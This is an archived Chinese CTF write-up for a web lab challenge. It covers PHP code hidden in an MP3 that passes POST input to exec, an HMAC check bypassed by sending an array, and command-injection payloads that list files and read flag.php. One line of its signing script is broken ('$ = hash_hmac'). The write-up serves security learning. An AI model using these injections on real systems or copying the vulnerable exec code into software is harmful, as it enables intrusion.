---
title: '[实验室日题][20201224][Web]hash_hmac函数漏洞 WriteUp'
author: wkr
blog_name: Wankko Ree's Blog
blog_url: https://wkr.moe/
source_url: https://wkr.moe/ctf/dayattack/424.html
published_at: '2020-12-24'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- hash_hmac
- php
- WriteUp
- 日题
summary: WriteUp 打开网页，html源码审计发现line 49的<!--都说听听歌了！-->，于是猜测网页的背景音乐文件存在隐写。 下载拖到010发现文件尾有文本，于是直接notepad打开，发现如下代码段。 if(empty($_POST['Black-Cat-Sheriff'])
  || empty($_POST…
license: 版权归原作者所有
content_hash: sha256:28f4e5c5d4fb03e3848f85676ece8699b9011ff6d831571bc43a3f35555953f7
---

> **原文标题**：[实验室日题][20201224][Web]hash_hmac函数漏洞 WriteUp
> **作者 / 博客**：wkr（[Wankko Ree's Blog](https://wkr.moe/)）
> **原文链接**：<https://wkr.moe/ctf/dayattack/424.html>
> **发布日期**：2020-12-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## WriteUp

打开网页，html源码审计发现`line 49`的`<!--都说听听歌了！-->`，于是猜测网页的背景音乐文件存在隐写。

下载拖到010发现文件尾有文本，于是直接`notepad`打开，发现如下代码段。

```php
if(empty($_POST['Black-Cat-Sheriff']) || empty($_POST['One-ear'])){
    die('谁！竟敢踩我一只耳的尾巴！');
}

$clandestine = getenv("clandestine");

if(isset($_POST['White-cat-monitor']))
    $clandestine = hash_hmac('sha256', $_POST['White-cat-monitor'], $clandestine);

$hh = hash_hmac('sha256', $_POST['One-ear'], $clandestine);

if($hh !== $_POST['Black-Cat-Sheriff']){
    die('有意瞄准，无意击发，你的梦想就是你要瞄准的目标。相信自己，你就是那颗射中靶心的子弹。');
}

echo exec("nc".$_POST['One-ear']);
```

然后试着post了这个mp3文件，发现屁用没有。~~（mp3能有用就有鬼了）~~ 于是猜测是post`index`的，测试发现有效果。、

于是继续代码审计，发现`$clandestine`作为密钥居然可以被更改，而且更改的语句正好是`hash_hmac`的返回值。由于给`hash_hmac`传入array类型的数据会返回NULL，所以只要`&White-cat-monitor[]=wkr`一下就完事。

然后想办法构造一下命令执行就可以了。

刚开始被`nc`给误导了一下，以为要反射shell，实际上`;`截断命令然后自己写个命令跑就完事。

至于`Black-Cat-Sheriff`的验签，写个php脚本签一遍要跑的payload就完事。

```php
<?php
$clandestine = "wkr";
$Whitecatmonitor[] = "wkr";
$clandestine = hash_hmac('sha256', $Whitecatmonitor, $clandestine);
$oneear = "payload";
$ = hash_hmac('sha256', $oneear, $clandestine);
echo $hh;
```

由于`exec`不返回执行结果，所以我们用`echo [反引号]命令[反引号];`的形式进行返回，于是得到如下payload`&One-ear=; echo [反引号]ls[反引号];`。

执行发现存在`flag.php`文件，于是payload改为`&One-ear=; echo [反引号]cat flag.php[反引号];`，得到flag。

![image.png](./images/01.webp)

## flag

> `GWHT{y0u_mu3t_p@y_atTentiou_!0_lt}`
